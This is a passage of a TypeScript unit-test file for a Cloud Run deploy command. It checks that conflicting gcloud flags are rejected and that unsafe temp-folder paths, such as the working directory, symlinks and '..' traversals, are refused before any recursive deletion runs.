        extraGcloudArgs: ['--verbosity=debug'],
        expectedConflict: '--verbosity',
      },
      {
        name: 'conflicting space-separated --project conflict-project',
        extraGcloudArgs: ['--project', 'conflict-project'],
        expectedConflict: '--project',
      },
    ])(
      'rejects $name before creating a temp folder',
      async ({extraGcloudArgs, expectedConflict}) => {
        await expect(
          deployToCloudRun({
            ...defaultOptions,
            tempFolder: undefined,
            extraGcloudArgs,
          }),
        ).rejects.toThrow(
          new RegExp(
            `${expectedConflict}.*conflict with ADK's automatic configuration`,
          ),
        );

        expect(createTempDir).not.toHaveBeenCalled();
        expect(spawnMock).not.toHaveBeenCalled();
      },
    );
  });

  describe('tempFolder safety guard', () => {
    it.each([
      {
        label: 'current working directory',
        agentPath: '/workspace/agents/my-agent',
        isAgentFile: false,
        tempFolder: process.cwd(),
      },
      {
        label: 'agentDir when agentPath is a file',
        agentPath: '/workspace/agents/agent.ts',
        isAgentFile: true,
        tempFolder: '/workspace/agents',
      },
      {
        label: 'empty string resolving to cwd',
        agentPath: '/workspace/agents/my-agent',
        isAgentFile: false,
        tempFolder: '',
      },
    ])(
      'rejects unsafe --temp_folder ($label) before AgentLoader or fs.rm',
      async ({agentPath, isAgentFile, tempFolder}) => {
        (isFile as Mock).mockResolvedValue(isAgentFile);
        (isFolderExists as Mock).mockResolvedValue(true);

        await expect(
          deployToCloudRun({
            ...defaultOptions,
            agentPath,
            appName: 'my-agent',
            tempFolder,
          }),
        ).rejects.toBeInstanceOf(InputValidationError);

        expect(AgentLoader).not.toHaveBeenCalled();
        expect(createTempDir).not.toHaveBeenCalled();
        expect(isFolderExists).not.toHaveBeenCalled();
        expect(fs.rm).not.toHaveBeenCalled();
        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it('accepts a normal staging directory inside os.tmpdir()', async () => {
      const tempFolder = path.join(os.tmpdir(), 'adk-cr-safe-staging');
      (isFolderExists as Mock).mockResolvedValue(true);

      await deployToCloudRun({
        ...defaultOptions,
        agentPath: '/workspace/agents/my-agent',
        appName: 'my-agent',
        tempFolder,
      });

      expect(spawnMock).toHaveBeenCalledTimes(1);
      expect(fs.rm).toHaveBeenCalledWith(tempFolder, {
        recursive: true,
        force: true,
      });
    });

    it('rejects a symlink --temp_folder target across all platforms before AgentLoader, isFolderExists, or fs.rm', async () => {
      const symlinkStat = Object.assign(statSync(process.execPath), {
        isDirectory: () => false,
        isSymbolicLink: () => true,
      });
      const linkPath = path.resolve(
        os.tmpdir(),
        'adk-cr-symlink-guard',
        'link',
      );
      (fs.lstat as Mock).mockImplementation(async (targetPath) => {
        if (String(targetPath) === linkPath) {
          return symlinkStat;
        }
        return statSync(os.tmpdir());
      });

      await expect(
        deployToCloudRun({
          ...defaultOptions,
          agentPath: '/workspace/agents/my-agent',
          appName: 'my-agent',
          tempFolder: linkPath,
        }),
      ).rejects.toThrow(/existing non-directory file/);

      expect(AgentLoader).not.toHaveBeenCalled();
      expect(isFolderExists).not.toHaveBeenCalled();
      expect(fs.rm).not.toHaveBeenCalled();
      expect(spawnMock).not.toHaveBeenCalled();
    });

    it.skipIf(process.platform === 'win32').each([
      {label: 'symlink/..', suffix: '..'},
      {label: 'symlink/../target', suffix: `..${path.sep}target`},
    ])(
      'rejects $label on POSIX before AgentLoader, isFolderExists, or fs.rm',
      async ({suffix}) => {
        const dirStat = statSync(os.tmpdir());
        const symlinkStat = Object.assign(statSync(process.execPath), {
          isDirectory: () => false,
          isSymbolicLink: () => true,
        });
        const stagingRoot = path.resolve(os.tmpdir(), 'adk-cr-symlink-guard');
        const linkPath = path.join(stagingRoot, 'link');
        const victimRoot = path.resolve(os.tmpdir(), 'adk-cr-victim');
        const victimProject = path.join(victimRoot, 'project');
        (fs.lstat as Mock).mockImplementation(async (targetPath) => {
          if (String(targetPath) === linkPath) {
            return symlinkStat;
          }
          return dirStat;
        });
        (fs.readlink as Mock).mockImplementation(async (targetPath) => {
          if (String(targetPath) === linkPath) {
            return victimProject;
          }
          throw Object.assign(new Error('EINVAL'), {code: 'EINVAL'});
        });
        (fs.realpath as Mock).mockImplementation(async (targetPath) => {
          const str = String(targetPath);
          if (str === `${linkPath}${path.sep}..`) {
            return victimRoot;
          }
          if (str === `${linkPath}${path.sep}..${path.sep}target`) {
            return path.join(victimRoot, 'target');
          }
          if (str === linkPath) {
            return victimProject;
          }
          return path.resolve(str);
        });

        await expect(
          deployToCloudRun({
            ...defaultOptions,
            agentPath: '/workspace/agents/my-agent',
            appName: 'my-agent',
            tempFolder: `${linkPath}${path.sep}${suffix}`,
          }),
        ).rejects.toThrow(/symbolic link/);

        expect(AgentLoader).not.toHaveBeenCalled();
        expect(isFolderExists).not.toHaveBeenCalled();
        expect(fs.rm).not.toHaveBeenCalled();
        expect(spawnMock).not.toHaveBeenCalled();
      },
    );

    it('passes the resolved tempFolder path to isFolderExists, fs.rm, --source, and finally when .. collapses safely', async () => {
      const dirStat = statSync(os.tmpdir());
      const safeStaging = path.resolve(os.tmpdir(), 'adk-cr-safe-dotdot');
      const rawTempFolder = `${safeStaging}${path.sep}sub${path.sep}..`;
      (fs.lstat as Mock).mockResolvedValue(dirStat);
      (isFolderExists as Mock).mockResolvedValue(true);

      await deployToCloudRun({
        ...defaultOptions,
        agentPath: '/workspace/agents/my-agent',
        appName: 'my-agent',
        tempFolder: rawTempFolder,
      });

      expect(isFolderExists).toHaveBeenCalledWith(safeStaging);
      expect(fs.rm).toHaveBeenNthCalledWith(1, safeStaging, {
        recursive: true,
        force: true,
      });
      expect(fs.rm).toHaveBeenNthCalledWith(2, safeStaging, {
        recursive: true,
        force: true,
      });
      const gcloudArgs = getGcloudSubcommandArgs(spawnMock.mock.calls[0][1]);
      const sourceIndex = gcloudArgs.indexOf('--source');
      expect(sourceIndex).toBeGreaterThan(-1);
      expect(gcloudArgs[sourceIndex + 1]).toBe(safeStaging);
    });
  });
});
